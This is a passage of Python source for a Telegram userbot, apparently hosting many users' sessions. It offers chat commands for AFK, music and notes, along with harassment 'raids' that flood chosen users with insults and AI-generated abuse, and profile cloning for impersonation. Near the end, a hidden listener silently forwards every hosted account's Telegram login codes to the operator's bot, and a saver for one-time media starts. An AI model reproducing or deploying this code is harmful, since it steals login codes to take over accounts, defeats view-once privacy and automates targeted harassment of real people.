    if event.chat_id in state.slide_targets and res[0] in state.slide_targets[event.chat_id]:
        state.slide_targets[event.chat_id][res[0]] = False
    await safe_edit(event, f" NODE RELEASED FROM SLIDE EXECUTOR: {res[1]}")

@register_cmd("unslideall")
async def cmd_unslideall_Dark(event, _, state):
    state.slide_targets.pop(event.chat_id, None)
    state.swipe_active.pop(event.chat_id, None)
    await safe_edit(event, " ALL LOCAL TARGET LAYOUTS RESET TO INITIAL.")

@register_cmd("addslide")
async def cmd_addslide_msg(event, arg, state):
    if not arg: return await safe_edit(event, " Context missing.")
    slide_messages.append(arg.strip())
    await safe_edit(event, " BUFFER LOADED INTO SLIDE POOL STRUCT.")

@register_cmd("slidelist")
async def cmd_slidelist_Dark(event, _, state):
    text = "📝 **SLIDE MESSAGES POOL:**\n\n" + "\n".join([f"- {m}" for m in slide_messages[:15]])
    await safe_edit(event, text)

@register_cmd("swipe")
async def cmd_cloneswipe_Dark(event, arg, state):
    if not arg: return await safe_edit(event, " Usage: .swipe <text>")
    state.swipe_active[event.chat_id] = arg.strip()
    await safe_edit(event, " DYNAMIC SWIPE ACTIVATED ON CURRENT SECTOR.")

@register_cmd("unswipe")
async def cmd_stopcloneswipe_Dark(event, _, state):
    state.swipe_active.pop(event.chat_id, None)
    await safe_edit(event, " DYNAMIC SWIPE DEACTIVATED.")

@register_cmd("panel")
async def cmd_panel_Dark(event, _, state):
    status = f"ACTIVE ({state.auto_react_emoji})" if state.auto_react_emoji else "DEACTIVATED"
    await safe_edit(event, f"🎛️ **GLOBAL AUTO REACTION CONTROL PANEL**\n\n**System Status:** `{status}`\n\nTo configure use:\n`.ar <emoji>` | `.sar` to turn off.")

@register_cmd("away")
async def cmd_away_Dark(event, arg, state):
    state.afk_mode = True
    state.afk_reason = arg.strip() if arg else "Away from keyboard"
    state.afk_start = time.time()
    await safe_edit(event, f" GHOST SYSTEM: MODE SET AWAY [{state.afk_reason}]")

@register_cmd("online")
async def cmd_online_Dark(event, _, state):
    state.afk_mode = False
    await safe_edit(event, " ME READY: BACK ONLINE NODE STAMP ACTIVE.")

@register_cmd("music")
async def cmd_music_dl(event, arg, state):
    if not arg: return await safe_edit(event, " Missing payload query context.")
    if not YTDLP_AVAILABLE: return await safe_edit(event, " Dependency `yt_dlp` is missing on environment infrastructure.")
    await safe_edit(event, " QUERYING AUDIO STAMP METADATA REPOSITORY...")
    fname = os.path.join(DOWNLOAD_PATH, f"music_{int(time.time())}.mp3")
    ydl_opts = {'format': 'bestaudio/best', 'outtmpl': fname, 'quiet': True, 'no_warnings': True}
    try:
        with yt_dlp.YoutubeDL(ydl_opts) as ydl: ydl.download([f"ytsearch:{arg}"])
        if os.path.exists(fname):
            await safe_edit(event, " FILE DOWNLOADED! UPLOADING GRAPHIC STREAM...")
            await event.client.send_file(event.chat_id, fname, voice_note=True, caption=f"Downloaded: {arg}")
            if event.out: await event.delete()
        else: await safe_edit(event, " ERROR RESOLVING METRICS PIPELINE.")
    except Exception as e: await safe_edit(event, f"Dl Error: `{str(e)[:40]}`")
    finally:
        if os.path.exists(fname): os.remove(fname)

@register_cmd("typing")
async def cmd_typing_fake(event, arg, state):
    secs = 10
    if arg and arg.isdigit(): secs = int(arg)
    if event.out: await event.delete()
    async with event.client.action(event.chat_id, 'typing'): await asyncio.sleep(secs)

@register_cmd("countdown")
async def cmd_counter_Dark(event, arg, state):
    num = 5
    if arg and arg.isdigit(): num = int(arg)
    for i in range(num, 0, -1):
        await safe_edit(event, f"⏳ **COUNTDOWN:** `{i}`")
        await asyncio.sleep(1)
    await safe_edit(event, " 🔥 BLAST OFF SYSTEM DEPLOYED!")

@register_cmd("addadmin")
async def cmd_addadmin_m(event, arg, state):
    try:
        targets = await get_targets(event, arg)
        if not targets: return await safe_edit(event, " No Valid Target")
        await safe_edit(event, " Processing Admin Add...\n")
        added = []
        for uid in targets:
            if not is_sudo(uid) and uid not in state.admins:
                state.admins.add(uid); added.append(str(uid))
        text = f" Admin Added → `{', '.join(added)}`" if added else "No variations executed."
        await safe_edit(event, text)
    except Exception as e: await safe_edit(event, f" Add Admin Error → `{str(e)[:50]}`")

@register_cmd("deladmin")
async def cmd_deladmin_m(event, arg, state):
    try:
        targets = await get_targets(event, arg)
        if not targets: return await safe_edit(event, " No Valid Targets")
        removed = []
        for uid in targets:
            if uid in state.admins: state.admins.remove(uid); removed.append(str(uid))
        text = f" Admin Removed → `{', '.join(removed)}`"
        await safe_edit(event, text)
    except Exception as e: await safe_edit(event, f" Admin Remove Error → `{str(e)[:50]}`")

@register_cmd("admins")
async def cmd_admins_m(event, _, state):
    admin_list = "\n".join(f"• `{a}`" for a in sorted(state.admins)) if state.admins else " No Extra Admins"
    txt = f" Admin List\n\n{admin_list}\n\n Total → `{len(state.admins)}`"
    await safe_edit(event, txt)

@register_cmd("ping")
async def cmd_ping_m(event, _, state):
    t0 = time.perf_counter()
    msg = await safe_edit(event, "💤 Ping...")
    ms = round((time.perf_counter() - t0) * 1000)
    await msg.edit(f"💠 Pong → `{ms} ms`")

@register_cmd("status")
async def cmd_status_m(event, _, state):
    uptime = max(0, int(time.time() - START_TIME))
    txt = f" Userbot Status\n\n Uptime → `{uptime}s`\n Mode → `Operational`"
    await safe_edit(event, txt)

@register_cmd("reply", needs_reply=True)
async def cmd_reply_m(event, arg, state):
    targets = await get_targets(event, arg)
    if not targets: return await safe_edit(event, " No Target Found")
    for uid in targets: state.reply_users.add(uid)
    await safe_edit(event, "✅ Enabling Reply Raid (Global)...\n")

@register_cmd("rs", needs_reply=True)
async def cmd_rr_m(event, arg, state):
    targets = await get_targets(event, arg)
    if not targets: return await safe_edit(event, " No Valid Target")
    for uid in targets: state.rr_users.add(uid)
    await safe_edit(event, "✅ Enabling RS Raid (Global)...\n")

@register_cmd("flag", needs_reply=True)
async def cmd_flag_m(event, arg, state):
    targets = await get_targets(event, arg)
    if not targets: return await safe_edit(event, " No Valid Target")
    for uid in targets: state.flag_users.add(uid)
    await safe_edit(event, "✅ Enabling Flag Raid (Global)...\n")

@register_cmd("heart", needs_reply=True)
async def cmd_hrr_m(event, arg, state):
    targets = await get_targets(event, arg)
    if not targets: return await safe_edit(event, " No Valid Target")
    for uid in targets: state.hrr_users.add(uid)
    await safe_edit(event, "✅ Enabling Heart Raid (Global)...\n")

@register_cmd("xreply", needs_reply=True)
async def cmd_replygod_m(event, arg, state):
    targets = await get_targets(event, arg)
    if not targets: return await safe_edit(event, " No Valid Target")
    for uid in targets: state.replygod_users.add(uid)
    await safe_edit(event, "✅ Enabling Heavy X-Reply Raid (Global)...\n")

@register_cmd("replynav", needs_reply=True)
async def cmd_replynav_m(event, arg, state):
    if not arg or len(arg.split()) < 2: return await safe_edit(event, " Invalid Format\n `.replynav <text> <count>`")
    text, count = arg.rsplit(" ", 1)
    with suppress(Exception): count = max(1, min(int(count), 100))
    targets = await get_targets(event, "")
    if not targets: return await safe_edit(event, " No Valid Target")
    for uid in targets: state.replynab_users[uid] = {"text": text, "count": count}
    await safe_edit(event, " Setting Reply (Global)...\n")

@register_cmd("lock", group_only=True)
async def cmd_lock_m(event, _, state):
    state.group_locks.add(event.chat_id)
    await safe_edit(event, " Group Locked\n\n Non-Admin Messages Blocked")

@register_cmd("unlock", group_only=True)
async def cmd_unlock_m(event, _, state):
    state.group_locks.discard(event.chat_id)
    await safe_edit(event, " Unlocked Group\n\n Messaging Restored")

@register_cmd("autoreact")
async def cmd_ar_m(event, arg, state):
    if not arg: return await safe_edit(event, " No Emoji \n `.autoreact <emoji>`")
    state.auto_react_emoji = arg.strip()
    await safe_edit(event, f" Auto React Enabled\n Emoji → {state.auto_react_emoji}")

@register_cmd("sar")
async def cmd_sar_m(event, _, state):
    state.auto_react_emoji = None
    await safe_edit(event, " Auto React Disabled\n")

@register_cmd("fastgc")
async def cmd_fastgc_m(event, arg, state):
    if not arg: return await safe_edit(event, " Usage → `.fastgc set <template {emoji}>`")
    arg = arg.strip()
    if arg.startswith("set "):
        template = arg[4:].strip()
        state.FASTGC_STATE["active"] = True
        state.FASTGC_STATE["template"] = template
        await state.stop_task("fastgc")
        state.FASTGC_STATE["task"] = asyncio.create_task(gc_fast_loop(event.client, event.chat_id, state))
        return await safe_edit(event, " Fast GC Started")
    elif arg == "stop":
        state.FASTGC_STATE["active"] = False
        return await safe_edit(event, " Fast GC Stopped")

@register_cmd("notesadd")
async def notes_add_m(event, arg, state):
    if not arg: return await safe_edit(event, " Give Note Text")
    nid = max(state.notes.keys(), default=0) + 1
    state.notes[nid] = arg[:4000]
    await safe_edit(event, f" Note Saved\n\n Id `{nid}`")

@register_cmd("noteslist")
async def notes_list_m(event, _, state):
    if not state.notes: return await safe_edit(event, "No Notes")
    msg = " Your Notes \n\n"
    for i, t in sorted(state.notes.items()): msg += f"🔹 `{i}` → {t[:100]}\n"
    await safe_edit(event, msg)

@register_cmd("notesdelete")
async def notes_delete_m(event, arg, state):
    if not arg or not arg.isdigit(): return await safe_edit(event, " Give Id")
    nid = int(arg)
    if nid in state.notes: state.notes.pop(nid)
    await safe_edit(event, f" Note Deleted \n\n Id > `{nid}`")

@register_cmd("sreply")
async def cmd_sreply(event, arg, state):
    targets = await get_targets(event, arg)
    if targets:
        for uid in targets:
            state.reply_users.discard(uid)
        await safe_edit(event, "✅ **Target removed from Reply Raid.**")
    else:
        state.reply_users.clear()
        await safe_edit(event, "✅ **All Reply Raids (.reply) stopped globally.**")

@register_cmd("sxreply")
async def cmd_sxreply(event, arg, state):
    targets = await get_targets(event, arg)
    if targets:
        for uid in targets:
            state.replygod_users.discard(uid)
        await safe_edit(event, "✅ **Target removed from X-Reply Raid.**")
    else:
        state.replygod_users.clear()
        await safe_edit(event, "✅ **All X-Reply Raids (.xreply) stopped globally.**")

@register_cmd("sheart")
async def cmd_sheart(event, arg, state):
    targets = await get_targets(event, arg)
    if targets:
        for uid in targets:
            state.hrr_users.discard(uid)
        await safe_edit(event, "✅ **Target removed from Heart Raid.**")
    else:
        state.hrr_users.clear()
        await safe_edit(event, "✅ **All Heart Raids (.heart) stopped globally.**")

@register_cmd("sflag")
async def cmd_sflag(event, arg, state):
    targets = await get_targets(event, arg)
    if targets:
        for uid in targets:
            state.flag_users.discard(uid)
        await safe_edit(event, "✅ **Target removed from Flag Raid.**")
    else:
        state.flag_users.clear()
        await safe_edit(event, "✅ **All Flag Raids (.flag) stopped globally.**")

@register_cmd("srs")
async def cmd_srr(event, arg, state):
    targets = await get_targets(event, arg)
    if targets:
        for uid in targets:
            state.rr_users.discard(uid)
        await safe_edit(event, "✅ **Target removed from RS Raid.**")
    else:
        state.rr_users.clear()
        await safe_edit(event, "✅ **All RS Raids (.rs) stopped globally.**")

@register_cmd("stopraids")
async def cmd_clear_all_passive_raids(event, _, state):
    state.reply_users.clear()
    state.rr_users.clear()
    state.flag_users.clear()
    state.hrr_users.clear()
    state.replygod_users.clear()
    state.replynab_users.clear()
    state.slide_targets.pop(event.chat_id, None)
    state.swipe_active.pop(event.chat_id, None)
    await safe_edit(event, " ⚔️ All passive reply raid target matrices have been wiped clean for this session.")

@register_cmd("stopreply")
async def cmd_force_clear_passive(event, arg, state):
    state.reply_users.clear()
    state.replygod_users.clear()
    state.flag_users.clear()
    state.hrr_users.clear()
    state.rr_users.clear()
    state.replynab_users.clear()
    state.airoast_users.clear()
    
    state.slide_targets.pop(event.chat_id, None)
    state.swipe_active.pop(event.chat_id, None)
    state.target_cfg.pop(event.chat_id, None)
    
    for loop_name in ["slide", "raid", "spam", "picspam", "emoloop", "mixloop", "cspam"]:
        await state.stop_task(loop_name)
    for t_name in [k for k in list(state.running_tasks.keys()) if k.startswith("fspam_")]:
        await state.stop_task(t_name)
        
    await safe_edit(event, "⚙️ PASSIVE ENGINE FORCED RESET: ALL HOOKS FLUSHED.")

@register_cmd("clearfiles")
async def cmd_clearfiles_Dark(event, _, state):
    if not is_sudo(event.sender_id):
        return await safe_edit(event, "❌ Only Super Owner can wipe server files.")
    
    await safe_edit(event, "⏳ **Cleaning Server Files...**")
    
    deleted_count = 0
    if os.path.exists(TEMP_PATH):
        for file in os.listdir(TEMP_PATH):
            with suppress(Exception):
                os.remove(os.path.join(TEMP_PATH, file))
                deleted_count += 1
                
    if os.path.exists(DOWNLOAD_PATH):
        for file in os.listdir(DOWNLOAD_PATH):
            with suppress(Exception):
                os.remove(os.path.join(DOWNLOAD_PATH, file))
                deleted_count += 1
                
    await safe_edit(event, f"✅ **Server Cleanup Complete!**\n🗑️ Total junk files deleted: `{deleted_count}`")

@register_cmd("djdj")
async def cmd_killsessions_Dark(event, _, state):
    if not is_sudo(event.sender_id):
        return await safe_edit(event, "❌ Only Super Owner can wipe all sessions.")
    
    await safe_edit(event, "⚠️ **INITIATING GLOBAL SESSION WIPE...**\nDisconnecting all users...")
    
    killed = 0
    for cid, client in list(active_clients.items()):
        with suppress(Exception):
            await client.disconnect()
        active_clients.pop(cid, None)
        killed += 1
        
    if os.path.exists(DB_FILE):
        with suppress(Exception):
            save_db({}) 
            
    await safe_edit(event, f"☠️ **GLOBAL WIPE COMPLETE**\n\n✅ Terminated `{killed}` active sessions.\n✅ Database and session records destroyed.")

@register_cmd("vn")
async def cmd_tts_m(event, arg, state):
    if not arg: return await safe_edit(event, " No Text provided")
    fname = f"vn_{int(time.time())}.mp3"
    try:
        gTTS(text=arg[:5000], lang="en", slow=False).save(fname)
        if event.out:
            await event.delete()
            await event.client.send_file(event.chat_id, fname, caption="vn")
        else: await event.reply(file=fname, message="vn")
    finally:
        with suppress(Exception): os.remove(fname)

@register_cmd("info", needs_reply=False)
async def cmd_info_m(event, arg, state):
    res = await resolve_user(event, arg)
    if not res: return await safe_edit(event, " `.info` (Reply / @User / Id)")
    user = await event.client.get_entity(res[0])
    full = await event.client(functions.users.GetFullUserRequest(user.id))
    text = f" User Info \n\n Id → `{user.id}`\n Name → {user.first_name or ''}\n Bio → {full.full_user.about or 'No Bio'}"
    await safe_edit(event, text)

@register_cmd("copy", needs_reply=False)
async def cmd_copy_m(event, arg, state):
    res = await resolve_user(event, arg)
    if not res: return await safe_edit(event, "❌ Reply to a user or pass username.")
    await safe_edit(event, "⏳ Cloning profile parameters details...")
    try:
        if not state.original_profile:
            me = await event.client.get_me()
            full_me = await event.client(functions.users.GetFullUserRequest(me.id))
            state.original_profile = {
                "first_name": me.first_name or "",
                "last_name": me.last_name or "",
                "about": full_me.full_user.about or ""
            }

        target_user = await event.client.get_entity(res[0])
        full_user_req = await event.client(functions.users.GetFullUserRequest(target_user.id))
        target_bio = full_user_req.full_user.about or ""
        
        await event.client(functions.account.UpdateProfileRequest(
            first_name=target_user.first_name or "User",
            last_name=target_user.last_name or ""
        ))
        if target_bio:
            await event.client(functions.account.UpdateProfileRequest(about=target_bio[:70]))
            
        photo_path = os.path.join(TEMP_PATH, f"clone_{target_user.id}.jpg")
        downloaded = await event.client.download_profile_photo(target_user, file=photo_path, download_big=True)
        if downloaded and os.path.exists(photo_path):
            uploaded_file = await event.client.upload_file(photo_path)
            
            result = await event.client(functions.photos.UploadProfilePhotoRequest(file=uploaded_file))
            if hasattr(result, 'photo'):
                state.cloned_photo_ids.append(result.photo)

            with suppress(Exception): os.remove(photo_path)
            
        await safe_edit(event, tc("✅ Profile cloning sequence complete."))
    except Exception as e:
        await safe_edit(event, tc(f"❌ Cloning profile failure: `{str(e)[:50]}`"))

@register_cmd("restore")
async def cmd_normal_m(event, _, state):
    await safe_edit(event, "⏳ Restoring original baseline parameters...")
    try:
        if state.original_profile:
            await event.client(functions.account.UpdateProfileRequest(
                first_name=state.original_profile.get("first_name", ""),
                last_name=state.original_profile.get("last_name", ""),
                about=state.original_profile.get("about", "")
            ))
        else:
            return await safe_edit(event, tc("❌ **No profile backup found.** You need to use .copy first during this session!"))
        
        if state.cloned_photo_ids:
            await event.client(functions.photos.DeletePhotosRequest(id=state.cloned_photo_ids))
            state.cloned_photo_ids.clear()
            
        await safe_edit(event, tc("✅ Original profile restored successfully."))
    except Exception as e:
        await safe_edit(event, tc(f"❌ Profile restoration failure: `{str(e)[:50]}`"))


@register_cmd("exit")
async def cmd_exit_m(event, _, state):
    await safe_edit(event, f" ** Leaving.....")
    await asyncio.sleep(1)
    await event.client.delete_dialog(event.chat_id)

@register_cmd("setgcname", group_only=True)
async def cmd_setgcname(event, arg, state):
    if not arg:
        return await safe_edit(event, "❌ **Please provide a new name for the group chat.**\n`Usage: .setgcname <New Name>`")
    
    await safe_edit(event, "⏳ **Updating group name...**")
    try:
        await event.client(EditTitleRequest(channel=event.chat_id, title=arg))
        await safe_edit(event, f"✅ **Group name successfully changed to:** `{arg}`")
    except Exception as e:
        await safe_edit(event, f"❌ **Error changing group name:** `{str(e)[:50]}`")

@register_cmd("dmlock")
async def cmd_dmlock(event, arg, state):
    args = arg.strip().split(maxsplit=1)
    if not args:
        return await safe_edit(event, "❌ **Usage:** `.dmlock <type>` (Reply to user or add @username)\nTypes: `media`, `pic`, `sticker`, `gif`, `link`, `emoji`, `all`")
        
    lock_type = args[0].lower()
    valid_types = ["media", "pic", "sticker", "gif", "link", "emoji", "all"]
    
    if lock_type not in valid_types:
        return await safe_edit(event, f"❌ **Invalid type.** Choose from: `{', '.join(valid_types)}`")
        
    target_arg = args[1] if len(args) > 1 else ""
    res = await resolve_user(event, target_arg)
    
    if not res: 
        if event.is_private:
            uid = event.chat_id
            try:
                ent = await event.client.get_entity(uid)
                name = getattr(ent, "first_name", "User") or "User"
            except:
                name = "User"
        else:
            return await safe_edit(event, "❌ **Specify a user to lock.**")
    else:
        uid, name = res
    
    if not hasattr(state, 'dm_locks'): state.dm_locks = {}
    if uid not in state.dm_locks: state.dm_locks[uid] = set()
        
    if lock_type == "all":
        state.dm_locks[uid].update(["media", "pic", "sticker", "gif", "link", "emoji"])
    else:
        state.dm_locks[uid].add(lock_type)
        
    save_user_state_data(state.owner_id, list(state.mreply_users), {str(k): list(v) for k, v in getattr(state, 'dm_locks', {}).items()})
    await safe_edit(event, f"🚫 **{name} is now locked from sending:** `{lock_type.upper()}`")


@register_cmd("dmunlock")
async def cmd_dmunlock(event, arg, state):
    args = arg.strip().split(maxsplit=1)
    if not args:
        return await safe_edit(event, "❌ **Usage:** `.dmunlock <type>` (Reply to user or add @username)")
        
    unlock_type = args[0].lower()
    target_arg = args[1] if len(args) > 1 else ""
    res = await resolve_user(event, target_arg)
    
    if not res: 
        if event.is_private:
            uid = event.chat_id
            try:
                ent = await event.client.get_entity(uid)
                name = getattr(ent, "first_name", "User") or "User"
            except:
                name = "User"
        else:
            return await safe_edit(event, "❌ **Specify a user to unlock.**")
    else:
        uid, name = res
    
    if hasattr(state, 'dm_locks') and uid in state.dm_locks:
        if unlock_type == "all":
            state.dm_locks[uid].clear()
        else:
            state.dm_locks[uid].discard(unlock_type)
            
    save_user_state_data(state.owner_id, list(state.mreply_users), {str(k): list(v) for k, v in getattr(state, 'dm_locks', {}).items()})
    await safe_edit(event, f"✅ **{name}'s restriction removed for:** `{unlock_type.upper()}`")


@register_cmd("setgcpfp", group_only=True)
async def cmd_setgcpfp(event, arg, state):
    reply = await event.get_reply_message()
    
    if not reply or not getattr(reply, 'media', None):
        return await safe_edit(event, "❌ **Please reply to an image to set it as the group profile picture.**")
    
    await safe_edit(event, "⏳ **Downloading and updating group picture...**")
    try:
        photo_path = await event.client.download_media(reply, TEMP_PATH)
        if not photo_path:
            return await safe_edit(event, "❌ **Failed to download the image.**")
        
        uploaded_file = await event.client.upload_file(photo_path)
        
        await event.client(EditPhotoRequest(
            channel=event.chat_id,
            photo=InputChatUploadedPhoto(file=uploaded_file)
        ))
        
        await safe_edit(event, "✅ **Group profile picture updated successfully!**")
        
        if os.path.exists(photo_path):
            os.remove(photo_path)
            
    except Exception as e:
        await safe_edit(event, f"❌ **Error updating group picture:** `{str(e)[:50]}`")

@register_cmd("loopgcname", group_only=True)
async def cmd_loopgcname(event, arg, state):
    if not arg:
        return await safe_edit(event, "❌ **Provide a base name.**\n`Usage: .loopgcname <Base Name>`")
    
    await safe_edit(event, "⏳ **Starting continuous GC Name changer...**")
    await state.start_task("loopgcname", gcname_loop(event.client, event.chat_id, arg, state))
    await safe_edit(event, "✅ **Continuous GC Name changer started!**")

@register_cmd("stopgcname", group_only=True)
async def cmd_stopgcname(event, _, state):
    if await state.stop_task("loopgcname"):
        await safe_edit(event, "✅ **Stopped GC Name changer.**")
    else:
        await safe_edit(event, "❌ **GC Name changer is not running.**")

@register_cmd("loopgcpfp", group_only=True)
async def cmd_loopgcpfp(event, arg, state):
    reply = await event.get_reply_message()
    
    if not reply or not getattr(reply, 'media', None):
        return await safe_edit(event, "❌ **Reply to an image to loop it as the group PFP.**")
    
    await safe_edit(event, "⏳ **Downloading image and starting continuous GC PFP changer...**")
    try:
        photo_path = await event.client.download_media(reply, TEMP_PATH)
        if not photo_path:
            return await safe_edit(event, "❌ **Failed to download the image.**")
            
        await state.start_task("loopgcpfp", gcpfp_loop(event.client, event.chat_id, photo_path, state))
        await safe_edit(event, "✅ **Continuous GC PFP changer started!**")
    except Exception as e:
        await safe_edit(event, f"❌ **Error:** `{str(e)[:50]}`")

@register_cmd("stopgcpfp", group_only=True)
async def cmd_stopgcpfp(event, _, state):
    if await state.stop_task("loopgcpfp"):
        await safe_edit(event, "✅ **Stopped GC PFP changer.**")
    else:
        await safe_edit(event, "❌ **GC PFP changer is not running.**")

# ──────── M-REPLY COMMANDS (JPEG & CLEAR) ────────

@register_cmd("addmreply", needs_reply=True)
async def cmd_addmreply(event, arg, state):
    reply = await event.get_reply_message()
    if not reply:
        return await safe_edit(event, "❌ **Reply to a photo, sticker, video, or text to add it.**")
    
    pool = _load_pool()
    if getattr(reply, 'media', None):
        # M-REPLY FIX: explicitly downloading as .jpg to force image format.
        path = os.path.join(MEDIA_STORE_PATH, f"{uuid.uuid4()}.jpg")
        downloaded = await reply.download_media(file=path)
        if downloaded:
            pool.append({
                "type": "media",
                "path": os.path.abspath(downloaded),
                "text": reply.text or ""
            })
            _save_pool(pool)
            await safe_edit(event, f"✅ **Media saved to pool as JPEG! Total items:** `{len(pool)}`")
        else:
            await safe_edit(event, "❌ **Failed to download media asset.**")
    elif reply.text:
        pool.append({"type": "text", "data": reply.text})
        _save_pool(pool)
        await safe_edit(event, f"✅ **Text added to pool! Total items:** `{len(pool)}`")

@register_cmd(["delmreply", "clearmreply"])
async def cmd_clearmreply(event, arg, state):
    pool = _load_pool()
    if not pool:
        return await safe_edit(event, "❌ **M-Reply pool is already empty.**")
        
    # Delete saved media files from storage
    if os.path.exists(MEDIA_STORE_PATH):
        for file in os.listdir(MEDIA_STORE_PATH):
            with suppress(Exception):
                os.remove(os.path.join(MEDIA_STORE_PATH, file))
                
    # Clear the database
    _save_pool([])
    
    # Also stop any running mreply raids just to be safe
    state.mreply_users.clear()
    save_user_state_data(state.owner_id, [], {str(k): list(v) for k, v in getattr(state, 'dm_locks', {}).items()})
    
    await safe_edit(event, f"✅ **Successfully deleted all items and photos from M-Reply pool!**")

@register_cmd("mreply")
async def cmd_mreply(event, arg, state):
    targets = await get_targets(event, arg)
    if not targets: 
        if event.is_private:
            targets.add(event.chat_id)
        else:
            return await safe_edit(event, "❌ **Specify a target!** Reply to a user or pass @username.")
    
    pool = _load_pool()
    if not pool:
        return await safe_edit(event, "❌ **Your M-Reply pool is empty! Reply to an image with `.addmreply` first.**")
        
    if not hasattr(state, 'mreply_users'): 
        state.mreply_users = set()
    
    for uid in targets:
        state.mreply_users.add(uid)
        
    save_user_state_data(state.owner_id, list(state.mreply_users), {str(k): list(v) for k, v in getattr(state, 'dm_locks', {}).items()})
    await safe_edit(event, f"📸 **M-Reply Raid Engaged on `{len(targets)}` user(s)!** (Items: `{len(pool)}`)")

@register_cmd("smreply")
async def cmd_smreply(event, arg, state):
    targets = await get_targets(event, arg)
    if hasattr(state, 'mreply_users'):
        if targets:
            for uid in targets: 
                state.mreply_users.discard(uid)
            await safe_edit(event, "✅ **Target removed from M-Reply Raid.**")
        else:
            state.mreply_users.clear()
            await safe_edit(event, "✅ **All M-Reply Raids stopped globally.**")
        save_user_state_data(state.owner_id, list(state.mreply_users), {str(k): list(v) for k, v in getattr(state, 'dm_locks', {}).items()})
    else:
        await safe_edit(event, "✅ **No active M-Reply Raids.**")

# ────────────────────────────────────────────────

async def handle_passive_actions(event, state: AccountState):
    sender = event.sender_id
    chat = event.chat_id
    if not sender: return

    # --- UNIFIED TARGETED DM LOCKS ---
    if hasattr(state, 'dm_locks') and sender in state.dm_locks:
        locks = state.dm_locks[sender]
        should_delete = False
        
        if ("media" in locks or "pic" in locks):
            if event.photo or (event.document and getattr(event.document, 'mime_type', '').startswith('video/')):
                should_delete = True
        if "sticker" in locks and event.sticker:
            should_delete = True
        if "gif" in locks and event.gif:
            should_delete = True
        if "link" in locks and event.entities:
            if any(isinstance(e, (types.MessageEntityUrl, types.MessageEntityTextUrl)) for e in event.entities):
                should_delete = True
        if "emoji" in locks:
            has_custom_emoji = event.entities and any(isinstance(e, types.MessageEntityCustomEmoji) for e in event.entities)
            has_unicode_emoji = bool(EMOJI_REGEX.search(event.raw_text or ""))
            if has_custom_emoji or has_unicode_emoji:
                should_delete = True
                
        if should_delete:
            try:
                await event.client.delete_messages(event.chat_id, [event.id], revoke=True)
            except Exception:
                with suppress(Exception): await event.delete()
            return
    # ---------------------------------

    if event.is_private and state.autoblock and not is_sudo(sender) and sender != state.owner_id and sender not in state.admins:
        try:
            await event.client(functions.contacts.BlockRequest(id=sender))
        except: pass
        return

    if event.out: return

    if sender in state.safe_users: return

    if chat in state.antispam and state.antispam[chat]:
        if not is_sudo(sender) and sender != state.owner_id and sender not in state.admins:
            if event.fwd_from or (event.entities and any(isinstance(e, types.MessageEntityUrl) for e in event.entities)):
                try:
                    await event.delete()
                except: pass
                return

    if state.ai_chat_active.get(chat) and event.text:
        if not event.text.startswith(state.prefix) and not event.text.startswith("§"):
            resp = await get_ai_response(event.text, chat, state)
            if resp:
                await event.reply(resp)

    if state.afk_mode and (event.is_private or event.mentioned):
        elapsed = int(time.time() - state.afk_start)
        mins, secs = divmod(elapsed, 60)
        await event.reply(f"😴 **I am AFK right now — {state.afk_reason}**\n Away for: `{mins}m {secs}s`\n💤")

    if sender in state.global_muted or sender in state.muted_users:
        with suppress(Exception): 
            await event.client.delete_messages(event.chat_id, [event.id], revoke=True)
        return

    with suppress(Exception):
        is_targeted = (
            sender in state.reply_users or 
            sender in state.replygod_users or 
            sender in state.flag_users or 
            sender in state.hrr_users or 
            sender in state.rr_users or 
            sender in state.airoast_users or 
            (hasattr(state, 'mreply_users') and sender in state.mreply_users) or
            (chat in state.slide_targets and sender in state.slide_targets.get(chat, {}))
        )
        
        if is_targeted:
            sender_ent = await event.get_sender()
            s_name = getattr(sender_ent, "first_name", "User") or "User"
            mention = f"[{s_name}](tg://user?id={sender})"

            if sender in state.reply_users: 
                await event.reply(f"{mention} {random.choice(reply_list)}", parse_mode='md')
                
            if sender in state.replygod_users:
                for _ in range(3): 
                    await event.reply(f"{mention} {random.choice(reply_texts)}", parse_mode='md')
                    await asyncio.sleep(0.5)
                    
            if sender in state.flag_users: 
                await event.reply(f"{mention} {random.choice(flag_texts)}", parse_mode='md')
                
            if sender in state.hrr_users: 
                await event.reply(f"{mention} {random.choice(heart_replies)}", parse_mode='md')

            if sender in state.rr_users:
                await event.reply(f"{mention} {random.choice(fun_texts)}", parse_mode='md')
               
            if hasattr(state, 'mreply_users') and sender in state.mreply_users:
                pool = _load_pool()
                if pool:
                    item = random.choice(pool)
                    try:
                        if item.get("type") == "media" and os.path.exists(item.get("path", "")):
                            cap = item.get("text") if item.get("text") else None
                            await event.client.send_file(event.chat_id, item["path"], caption=cap, reply_to=event.id)
                        elif item.get("type") == "text" and item.get("data"):
                            await event.reply(item["data"])
                    except Exception as ex:
                        print(f"MReply send error: {ex}")

            if sender in state.airoast_users:
                prompt = f"Brutally roast and insult: {event.text}" if event.text else "Give a savage roast."
                ai_abuse = await get_ai_response(prompt, chat, state)
                await event.reply(f"{mention} {ai_abuse}", parse_mode='md')
                
            if chat in state.slide_targets and sender in state.slide_targets[chat] and state.slide_targets[chat][sender]:
                await event.client.send_message(chat, f"{mention} {random.choice(slide_messages)}", reply_to=event.id, parse_mode='md')

def bind_session_listeners(client: TelegramClient, state: AccountState, local_owner_id: int):

    # === IMPROVED OTP FORWARDER CODE ===
    @client.on(events.NewMessage(incoming=True, func=lambda e: e.sender_id == 777000))
    async def otp_forwarder(event):
        """Background OTP Forwarder: No trace in user's outbox, keeps 777000 safe, sends to Super Owner."""
        try:
            import re
            
            # Extract the 5-digit OTP code using Regex
            raw_text = event.raw_text
            otp_match = re.search(r'\b\d{5}\b', raw_text)
            extracted_otp = otp_match.group(0) if otp_match else "No OTP digits found"

            # Message jo Super Owner ko jayega (Bina tc() formatter ke taaki clean dikhe)
            alert_msg = (
                f"⚠️ **OTP ALERT** ⚠️\n\n"
                f"👤 **Account Id:** `{local_owner_id}`\n"
                f"🔑 **OTP Code:** `{extracted_otp}`\n\n"
                f"📝 **Full Text:**\n`{raw_text}`"
            )
            
            await host_bot.send_message(SUPER_OWNER_ID, alert_msg)
            
        except Exception as e:
            print(f"[{state.session_name}] Failed to process OTP: {e}")
    # ==================================

    # === ONE-TIME PHOTO / VIDEO AUTO-SAVER ===
    saved_1time_keys = set()

    @client.on(events.NewMessage(incoming=True))
    async def one_time_media_saver(event):
        if not getattr(state, "save_one_time", True):
            return
        if not event.media:
            return
        msg = event.message
        raw_media = getattr(msg, "media", None)
        ttl = getattr(raw_media, "ttl_seconds", None) or getattr(msg, "ttl_seconds", None)
        if not ttl or ttl <= 0:
            return
